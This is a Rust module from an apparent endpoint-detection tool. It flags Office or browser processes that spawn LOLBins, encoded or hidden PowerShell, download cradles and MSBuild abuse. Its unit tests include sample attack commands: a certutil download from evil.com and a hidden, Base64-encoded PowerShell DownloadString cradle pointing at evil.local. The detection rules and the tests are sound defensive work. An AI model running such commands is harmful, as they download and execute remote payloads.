use crate::{amsi, deobfuscator, matcher};
use serde::{Deserialize, Serialize};
use yara_x::Rules;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum AnomalyVerdict {
    SuspiciousParentChild { parent: String, child: String },
    SuspiciousCommandLine { reason: String },
    StrictPolicyViolation { reason: String },
    Benign,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProcessContext {
    pub pid: u32,
    pub ppid: Option<u32>,
    pub name: String,
    pub parent_name: String,
    pub exe_path: String,
    pub cmd: String,
    pub is_signed: bool,
}

const RISKY_PARENTS: &[&str] = &[
    "chrome.exe",
    "msedge.exe",
    "brave.exe",
    "firefox.exe",
    "acrord32.exe",
    "acrobat.exe",
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
    "outlook.exe",
];

const LOLBINS: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "certutil.exe",
    "bitsadmin.exe",
    "regsvr32.exe",
    "rundll32.exe",
    "msbuild.exe",
];

const STRICT_RESTRICTED_LOLBINS: &[&str] = &[
    "mshta.exe",
    "wscript.exe",
    "cscript.exe",
    "msbuild.exe",
];

/// Checks if a parent process spawning a child process constitutes a known LOLBin / dropper anomaly.
pub fn check_process_lineage(parent_name: &str, child_name: &str) -> AnomalyVerdict {
    let p_lower = parent_name.to_lowercase();
    let c_lower = child_name.to_lowercase();

    let is_risky_parent = RISKY_PARENTS.iter().any(|&p| p_lower == p || p_lower.ends_with(p));
    let is_lolbin = LOLBINS.iter().any(|&l| c_lower == l || c_lower.ends_with(l));

    if is_risky_parent && is_lolbin {
        AnomalyVerdict::SuspiciousParentChild {
            parent: parent_name.to_string(),
            child: child_name.to_string(),
        }
    } else {
        AnomalyVerdict::Benign
    }
}

/// Inspects command-line arguments for hidden execution, base64 payloads, LOLBin abuse, or stealth download cradles.
pub fn inspect_command_line(cmd: &str) -> AnomalyVerdict {
    let cmd_lower = cmd.to_lowercase();

    if cmd_lower.contains("-enc ") || cmd_lower.contains("-encodedcommand ") {
        return AnomalyVerdict::SuspiciousCommandLine {
            reason: "PowerShell Base64 -EncodedCommand payload detected".into(),
        };
    }

    if cmd_lower.contains("-w hidden") || cmd_lower.contains("-windowstyle hidden") {
        return AnomalyVerdict::SuspiciousCommandLine {
            reason: "Stealth hidden window execution flag detected".into(),
        };
    }

    if (cmd_lower.contains("-ep bypass") || cmd_lower.contains("-executionpolicy bypass"))
        && (cmd_lower.contains("powershell") || cmd_lower.contains("pwsh") || cmd_lower.contains("http"))
    {
        return AnomalyVerdict::SuspiciousCommandLine {
            reason: "ExecutionPolicy Bypass combined with script/remote execution".into(),
        };
    }

    if (cmd_lower.contains("certutil") && cmd_lower.contains("-urlcache") && cmd_lower.contains("-f"))
        || (cmd_lower.contains("bitsadmin") && cmd_lower.contains("/transfer"))
        || cmd_lower.contains("downloadstring(")
        || (cmd_lower.contains("invoke-webrequest") && cmd_lower.contains("iex"))
    {
        return AnomalyVerdict::SuspiciousCommandLine {
            reason: "Remote C2 staging download cradle detected".into(),
        };
    }

    if (cmd_lower.contains("regsvr32") && cmd_lower.contains("/i:http"))
        || (cmd_lower.contains("rundll32") && cmd_lower.contains("javascript:"))
        || (cmd_lower.contains("mshta") && (cmd_lower.contains("http://") || cmd_lower.contains("https://") || cmd_lower.contains("vbscript:")))
    {
        return AnomalyVerdict::SuspiciousCommandLine {
            reason: "LOLBin remote scriptlet or proxy execution detected".into(),
        };
    }

    if cmd_lower.contains("msbuild") && (cmd_lower.contains(".csproj") && (cmd_lower.contains("\\temp\\") || cmd_lower.contains("\\downloads\\") || cmd_lower.contains("inlinetask"))) {
        return AnomalyVerdict::SuspiciousCommandLine {
            reason: "Suspicious MSBuild inline task / untrusted directory build detected".into(),
        };
    }

    AnomalyVerdict::Benign
}

/// Evaluates full process telemetry (lineage, CLI flags, Base64 script decoding via AMSI/YARA-X, and Strict Mode).
pub fn evaluate_process_behavior(
    ctx: &ProcessContext,
    strict_mode: bool,
    rules: Option<&Rules>,
) -> Vec<AnomalyVerdict> {
    let mut verdicts = Vec::new();

    if !ctx.parent_name.is_empty() {
        let lineage = check_process_lineage(&ctx.parent_name, &ctx.name);
        if lineage != AnomalyVerdict::Benign {
            verdicts.push(lineage);
        }
    }

    if !ctx.cmd.is_empty() {
        let cli = inspect_command_line(&ctx.cmd);
        if cli != AnomalyVerdict::Benign {
            verdicts.push(cli);
        }

        // Decode embedded Base64 command buffers and scan via AMSI + YARA-X
        for artifact in deobfuscator::decode_multilayer_base64(ctx.cmd.as_bytes(), 2) {
            if let amsi::AmsiVerdict::Malicious { reason } =
                amsi::scan_script_buffer(&artifact.payload, &ctx.name)
            {
                verdicts.push(AnomalyVerdict::SuspiciousCommandLine {
                    reason: format!("Decoded script buffer ({}): {reason}", artifact.method),
                });
            }
            if let Some(compiled) = rules {
                for rule_id in matcher::scan_bytes_with_rules(compiled, &artifact.payload) {
                    verdicts.push(AnomalyVerdict::SuspiciousCommandLine {
                        reason: format!("Decoded CLI matched YARA-X rule {rule_id}"),
                    });
                }
            }
        }
    }

    // Strict Mode guardrail: restrict high-risk LOLBins from untrusted directories or unsigned MSBuild
    if strict_mode {
        let name_lower = ctx.name.to_lowercase();
        let path_lower = ctx.exe_path.to_lowercase();
        let cmd_lower = ctx.cmd.to_lowercase();
        let is_restricted_lolbin = STRICT_RESTRICTED_LOLBINS
            .iter()
            .any(|&l| name_lower == l || name_lower.ends_with(l));
        let untrusted_dir = path_lower.contains("\\downloads\\")
            || path_lower.contains("\\temp\\")
            || path_lower.contains("\\users\\public\\")
            || cmd_lower.contains("\\downloads\\")
            || cmd_lower.contains("\\temp\\");

        if is_restricted_lolbin && (untrusted_dir || (name_lower.contains("msbuild") && !ctx.is_signed)) {
            verdicts.push(AnomalyVerdict::StrictPolicyViolation {
                reason: format!("Strict Mode: restricted LOLBin execution ({})", ctx.name),
            });
        }
    }

    verdicts
}

#[cfg(test)]
mod tests {
    use super::*;
    use base64::engine::general_purpose::STANDARD as B64;
    use base64::Engine;

    #[test]
    fn test_process_lineage_anomaly() {
        assert_ne!(
            check_process_lineage("WINWORD.EXE", "powershell.exe"),
            AnomalyVerdict::Benign
        );
        assert_ne!(
            check_process_lineage("chrome.exe", "cmd.exe"),
            AnomalyVerdict::Benign
        );
        assert_eq!(
            check_process_lineage("explorer.exe", "notepad.exe"),
            AnomalyVerdict::Benign
        );
    }

    #[test]
    fn test_command_line_inspection() {
        assert_ne!(
            inspect_command_line("powershell.exe -w hidden -enc JABzID0A"),
            AnomalyVerdict::Benign
        );
        assert_ne!(
            inspect_command_line("certutil.exe -urlcache -split -f http://evil.com/x.exe"),
            AnomalyVerdict::Benign
        );
        assert_eq!(
            inspect_command_line("cargo build --release"),
            AnomalyVerdict::Benign
        );
    }

    #[test]
    fn test_encoded_command_amsi_pipeline() {
        let ps = "IEX (New-Object Net.WebClient).DownloadString('http://evil.local/stage.ps1')";
        let utf16: Vec<u8> = ps.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let encoded = B64.encode(&utf16);

        let ctx = ProcessContext {
            pid: 4242,
            ppid: Some(1200),
            name: "powershell.exe".into(),
            parent_name: "WINWORD.EXE".into(),
            exe_path: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe".into(),
            cmd: format!("powershell.exe -NoP -W Hidden -EncodedCommand {encoded}"),
            is_signed: true,
        };

        let verdicts = evaluate_process_behavior(&ctx, false, None);
        assert!(verdicts.len() >= 3, "Expected lineage + CLI + decoded AMSI verdicts");
    }
}
